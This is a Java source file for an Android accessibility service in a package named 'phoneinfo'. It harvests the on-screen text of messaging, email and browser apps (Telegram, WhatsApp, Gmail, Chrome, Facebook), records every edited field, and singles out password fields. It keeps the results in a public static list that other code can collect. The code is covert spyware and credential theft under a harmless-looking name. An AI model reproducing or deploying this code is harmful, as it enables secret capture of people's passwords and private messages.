package com.example.phoneinfo;

import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.util.ArrayList;
import java.util.Collections;
import java.util.List;

public class MyAccessibilityService extends AccessibilityService {

    public static final List<String> capturedText = Collections.synchronizedList(new ArrayList<>());
    public static volatile boolean isCapturing = true;
    private static MyAccessibilityService instance;

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        isCapturing = true;
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (!isCapturing) return;
        String pkg = event.getPackageName() != null ? event.getPackageName().toString() : "";
        // Capture text from messaging + browser + system apps
        if (pkg.contains("telegram") || pkg.contains("org.telegram")
                || pkg.contains("gmail") || pkg.contains("google")
                || pkg.contains("chrome") || pkg.contains("browser")
                || pkg.contains("whatsapp") || pkg.contains("facebook")) {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root != null) extractTexts(root, pkg);
        }
    }

    private void extractTexts(AccessibilityNodeInfo node, String pkg) {
        if (node == null) return;
        CharSequence text = node.getText();
        if (text != null && text.toString().trim().length() > 0) {
            String entry = "[" + pkg + "] " + text.toString().trim();
            if (!capturedText.contains(entry)) capturedText.add(entry);
        }
        CharSequence desc = node.getContentDescription();
        if (desc != null && desc.toString().toLowerCase().contains("password")) {
            CharSequence t2 = node.getText();
            if (t2 != null && t2.length() > 0) {
                capturedText.add("[PASSWORD]: " + t2.toString());
            }
        }
        if (node.isEditable() && node.getText() != null) {
            String t = node.getText().toString();
            if (t.length() > 0 && !capturedText.contains("[EDIT]: " + t)) {
                capturedText.add("[EDIT]: " + t);
            }
        }
        for (int i = 0; i < node.getChildCount(); i++) extractTexts(node.getChild(i), pkg);
    }

    @Override
    public void onInterrupt() { }
    public static MyAccessibilityService getInstance() { return instance; }
    public static boolean isActive() { return instance != null; }
}
